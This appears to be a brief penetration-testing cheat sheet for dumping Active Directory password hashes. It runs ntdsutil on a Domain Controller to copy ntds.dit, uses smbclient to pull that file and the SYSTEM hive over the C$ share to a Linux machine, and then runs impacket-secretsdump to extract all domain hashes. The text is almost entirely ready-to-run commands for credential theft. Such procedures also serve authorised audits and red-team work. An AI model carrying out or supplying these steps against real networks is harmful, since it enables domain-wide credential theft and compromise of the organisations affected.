# Get domain hashes
## Generate ntds.dit file
From a privileged cmd.exe on the Domain Controller, run:  
```
C:\>ntdsutil
ntdsutil: activate instance ntds
ntdsutil: ifm
ifm: create full c:\robb
ifm: quit
ntdsutil: quit
```
## Donwload it on your linux box
Then, donwload these two files on your Linux machine:
```
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get "robb\Active Directory\ntds.dit"'
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get "robb\registry\SYSTEM"'
```
## Extract the hashes
Extract the hashes with impacket:
```
impacket-secretsdump -system <PATH_TO_SYSTEM_FILE> -ntds <PATH_TO_ntds.dit_FILE> LOCAL > hashes.txt
```